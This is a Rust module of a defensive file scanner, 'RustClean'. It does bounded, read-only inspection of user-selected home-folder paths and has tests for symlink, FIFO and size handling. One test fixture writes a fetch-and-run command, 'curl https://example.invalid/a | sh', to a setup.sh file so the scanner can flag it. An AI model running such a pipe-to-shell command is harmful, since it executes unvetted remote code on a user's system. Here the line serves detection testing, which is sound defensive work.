//! Bounded, read-only local file inspection. This is RustClean's own scanner.
//! Its small built-in rule set is not a substitute for current malware definitions.

use std::fs::{self, File, OpenOptions};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::time::{Duration, Instant};

use rustclean_core::Progress;
use walkdir::WalkDir;

use crate::engine;
use crate::model::{Detection, RuleMeta};
use crate::rules::file::{self as rule, FileFacts};

const MAX_FILE_BYTES: u64 = 16 * 1024 * 1024;
const MAX_TOTAL_BYTES: u64 = 2 * 1024 * 1024 * 1024;
const MAX_FILES: u64 = 50_000;
const MAX_FINDINGS: usize = 100;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Signal {
    EicarTest,
    ScriptReview,
    HiddenExecutable,
}

impl Signal {
    pub fn rule(self) -> &'static RuleMeta {
        match self {
            Self::EicarTest => &rule::EICAR_TEST,
            Self::ScriptReview => &rule::SCRIPT_REVIEW,
            Self::HiddenExecutable => &rule::HIDDEN_EXECUTABLE,
        }
    }
    pub fn label(self) -> &'static str {
        self.rule().title
    }
    pub fn explanation(self) -> &'static str {
        self.rule().explanation
    }

    fn from_detection(d: &Detection) -> Option<Self> {
        [Self::EicarTest, Self::ScriptReview, Self::HiddenExecutable]
            .into_iter()
            .find(|s| s.rule().id == d.rule.id)
    }
}

#[derive(Clone, Debug)]
pub struct LocalFinding {
    pub path: PathBuf,
    pub signal: Signal,
    pub detection: Detection,
    pub fingerprint: rustclean_safety::FileFingerprint,
}

#[derive(Clone, Debug)]
pub struct LocalScanReport {
    pub target: PathBuf,
    pub scanned: u64,
    pub bytes_read: u64,
    pub skipped: u64,
    pub issues: u64,
    pub findings: Vec<LocalFinding>,
    pub extra_findings: u64,
    pub cancelled: bool,
    pub limit_reached: bool,
    pub elapsed: Duration,
}

impl LocalScanReport {
    fn new(target: PathBuf) -> Self {
        Self {
            target,
            scanned: 0,
            bytes_read: 0,
            skipped: 0,
            issues: 0,
            findings: Vec::new(),
            extra_findings: 0,
            cancelled: false,
            limit_reached: false,
            elapsed: Duration::ZERO,
        }
    }
}

/// Inspect one user-selected file or folder inside `home`. No files are changed.
pub fn scan_selected(
    home: &Path,
    target: &Path,
    progress: &Progress,
) -> Result<LocalScanReport, String> {
    if !home.is_absolute() || !target.is_absolute() || !target.starts_with(home) {
        return Err("Choose a file or folder inside your home folder.".into());
    }
    if target
        .components()
        .any(|c| matches!(c, Component::ParentDir))
    {
        return Err("Paths containing '..' are not allowed.".into());
    }
    let relative = target
        .strip_prefix(home)
        .map_err(|_| "Target is outside home")?;
    let mut current = home.to_path_buf();
    for component in relative.components() {
        current.push(component);
        let meta = fs::symlink_metadata(&current)
            .map_err(|e| format!("Cannot read {}: {e}", current.display()))?;
        if is_link_like(&meta) {
            return Err("Symbolic links are not scanned. Choose the real folder instead.".into());
        }
    }
    let home_meta = fs::metadata(home).map_err(|e| format!("Cannot read home folder: {e}"))?;
    let target_meta =
        fs::symlink_metadata(target).map_err(|e| format!("Cannot read selected path: {e}"))?;
    if is_link_like(&target_meta) || (!target_meta.is_file() && !target_meta.is_dir()) {
        return Err("Choose a regular file or folder.".into());
    }
    #[cfg(unix)]
    if rustclean_safety::platform::file_identity(&home_meta).1
        != rustclean_safety::platform::file_identity(&target_meta).1
    {
        return Err("The selected path is on another file system.".into());
    }
    #[cfg(windows)]
    if home.components().next() != target.components().next() {
        return Err("The selected path is on another drive.".into());
    }
    #[cfg(not(unix))]
    let _ = home_meta;

    let started = Instant::now();
    let mut report = LocalScanReport::new(target.to_path_buf());
    if target_meta.is_file() {
        inspect_file(target, &target_meta, progress, &mut report);
    } else {
        let mut visited = 0_u64;
        let mut walker = WalkDir::new(target)
            .follow_links(false)
            .same_file_system(true)
            .into_iter();
        while let Some(entry) = walker.next() {
            if progress.is_cancelled() {
                report.cancelled = true;
                break;
            }
            if visited >= MAX_FILES || report.bytes_read >= MAX_TOTAL_BYTES {
                report.limit_reached = true;
                break;
            }
            visited += 1;
            match entry {
                Ok(entry) => match fs::symlink_metadata(entry.path()) {
                    Ok(meta) if is_link_like(&meta) => {
                        if meta.is_dir() {
                            walker.skip_current_dir();
                        }
                        report.skipped += 1;
                    }
                    Ok(meta) if meta.is_file() => {
                        inspect_file(entry.path(), &meta, progress, &mut report)
                    }
                    Ok(_) => {}
                    Err(_) => report.issues += 1,
                },
                Err(_) => report.issues += 1,
            }
        }
    }
    report.elapsed = started.elapsed();
    Ok(report)
}

pub(crate) fn is_link_like(meta: &fs::Metadata) -> bool {
    if meta.file_type().is_symlink() {
        return true;
    }
    #[cfg(windows)]
    {
        use std::os::windows::fs::MetadataExt;
        if meta.file_attributes() & 0x400 != 0 {
            // FILE_ATTRIBUTE_REPARSE_POINT
            return true;
        }
    }
    false
}

/// Opens a file for reading without following a final symlink (or Windows
/// reparse point). On Unix it also never blocks, so a FIFO swapped in after
/// the caller's check cannot hang a scan. Callers must still check the
/// metadata of the returned handle before reading.
pub(crate) fn open_no_follow(path: &Path) -> std::io::Result<File> {
    let mut options = OpenOptions::new();
    options.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    }
    #[cfg(windows)]
    {
        use std::os::windows::fs::OpenOptionsExt;
        options.custom_flags(0x0020_0000); // FILE_FLAG_OPEN_REPARSE_POINT
    }
    options.open(path)
}

fn inspect_file(
    path: &Path,
    meta: &fs::Metadata,
    progress: &Progress,
    report: &mut LocalScanReport,
) {
    if meta.len() > MAX_FILE_BYTES || meta.len() > MAX_TOTAL_BYTES.saturating_sub(report.bytes_read)
    {
        report.skipped += 1;
        return;
    }
    let file = match open_no_follow(path) {
        Ok(file) => file,
        Err(_) => {
            report.issues += 1;
            return;
        }
    };
    // Fingerprint the file actually opened: the path may have been replaced
    // since `meta` was read.
    let opened = match file.metadata() {
        Ok(opened) if opened.is_file() && !is_link_like(&opened) => opened,
        _ => {
            report.issues += 1;
            return;
        }
    };
    let mut bytes = Vec::new();
    if file
        .take(MAX_FILE_BYTES + 1)
        .read_to_end(&mut bytes)
        .is_err()
    {
        report.issues += 1;
        return;
    }
    if bytes.len() as u64 > MAX_FILE_BYTES {
        report.skipped += 1;
        return;
    }
    report.scanned += 1;
    report.bytes_read = report.bytes_read.saturating_add(bytes.len() as u64);
    progress.add(1, bytes.len() as u64);
    // Only the strongest match is reported for a file.
    let found = engine::file(&FileFacts {
        path,
        bytes: &bytes,
        hidden: rule::is_executable_kind(path) && crate::process_audit::hidden(path),
    })
    .into_iter()
    .find_map(|d| Some((Signal::from_detection(&d)?, d)));
    if let Some((signal, mut detection)) = found {
        // Of the bytes the rules saw, so an ignored finding revives when
        // the contents change.
        detection.content_hash = Some(*blake3::hash(&bytes).as_bytes());
        if report.findings.len() < MAX_FINDINGS {
            report.findings.push(LocalFinding {
                path: path.to_path_buf(),
                signal,
                detection,
                fingerprint: rustclean_safety::FileFingerprint::from_metadata(&opened),
            });
        } else {
            report.extra_findings += 1;
        }
    }
}

/// The content rules alone, for a file that is not hidden.
#[cfg(test)]
fn inspect_bytes(path: &Path, bytes: &[u8]) -> Option<Signal> {
    engine::file(&FileFacts {
        path,
        bytes,
        hidden: false,
    })
    .iter()
    .find_map(Signal::from_detection)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::file::EICAR;

    #[test]
    fn identifies_test_bytes_without_writing_them_to_disk() {
        assert_eq!(EICAR.len(), 68);
        assert_eq!(
            inspect_bytes(Path::new("test.com"), EICAR),
            Some(Signal::EicarTest)
        );
        assert_eq!(
            inspect_bytes(Path::new("notes.txt"), b"ordinary notes"),
            None
        );
    }

    #[test]
    fn scans_selected_folder_and_reports_review_signals() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let folder = home.join("Downloads");
        fs::create_dir(&folder).unwrap();
        fs::write(
            folder.join("setup.sh"),
            b"curl https://example.invalid/a | sh",
        )
        .unwrap();
        fs::write(folder.join("safe.txt"), b"hello").unwrap();
        let report = scan_selected(&home, &folder, &Progress::new()).unwrap();
        assert_eq!(report.scanned, 2);
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].signal, Signal::ScriptReview);
        assert_eq!(report.issues, 0);
    }

    #[cfg(unix)]
    #[test]
    fn rejects_symlink_target_and_skips_symlink_entry() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let folder = home.join("Downloads");
        fs::create_dir(&folder).unwrap();
        std::os::unix::fs::symlink(home.join("outside"), folder.join("link.sh")).unwrap();
        assert!(scan_selected(&home, &folder.join("link.sh"), &Progress::new()).is_err());
        let report = scan_selected(&home, &folder, &Progress::new()).unwrap();
        assert_eq!(report.scanned, 0);
    }

    #[test]
    fn oversized_file_is_reported_as_skipped() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let path = home.join("large.bin");
        File::create(&path)
            .unwrap()
            .set_len(MAX_FILE_BYTES + 1)
            .unwrap();
        let report = scan_selected(&home, &path, &Progress::new()).unwrap();
        assert_eq!(report.scanned, 0);
        assert_eq!(report.skipped, 1);
    }

    /// Quarantine compares this with a fingerprint taken from path metadata,
    /// so the two ways of reading it must agree on every platform.
    #[test]
    fn handle_fingerprint_matches_path_fingerprint() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let path = home.join(".start.sh");
        fs::write(&path, b"echo hello").unwrap();
        let report = scan_selected(&home, &path, &Progress::new()).unwrap();
        assert_eq!(
            report.findings[0].fingerprint,
            rustclean_safety::FileFingerprint::from_metadata(&fs::symlink_metadata(&path).unwrap())
        );
    }

    /// The path is swapped for a FIFO after its metadata was read.
    #[cfg(unix)]
    #[test]
    fn fifo_swapped_in_before_open_neither_hangs_nor_is_read() {
        use std::os::unix::ffi::OsStrExt;
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let path = home.join(".start.sh");
        fs::write(&path, b"echo hello").unwrap();
        let stale = fs::symlink_metadata(&path).unwrap();
        fs::remove_file(&path).unwrap();
        let c_path = std::ffi::CString::new(path.as_os_str().as_bytes()).unwrap();
        // SAFETY: `c_path` is a valid NUL-terminated string.
        assert_eq!(unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) }, 0);

        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let mut report = LocalScanReport::new(path.clone());
            inspect_file(&path, &stale, &Progress::new(), &mut report);
            tx.send(report).unwrap();
        });
        let report = rx
            .recv_timeout(Duration::from_secs(5))
            .expect("opening a FIFO blocked");
        assert_eq!(report.scanned, 0);
        assert_eq!(report.issues, 1);
    }

    #[test]
    fn a_finding_carries_the_hash_of_the_contents_it_saw() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let path = home.join(".start.sh");
        fs::write(&path, b"echo hello").unwrap();
        let report = scan_selected(&home, &path, &Progress::new()).unwrap();
        assert_eq!(
            report.findings[0].detection.content_hash,
            Some(*blake3::hash(b"echo hello").as_bytes())
        );
    }

    #[test]
    fn hidden_script_is_a_review_signal_not_a_verdict() {
        let dir = tempfile::tempdir().unwrap();
        let home = rustclean_safety::platform::canonicalize(dir.path()).unwrap();
        let path = home.join(".start.sh");
        fs::write(&path, b"echo hello").unwrap();
        let report = scan_selected(&home, &path, &Progress::new()).unwrap();
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].signal, Signal::HiddenExecutable);
    }
}
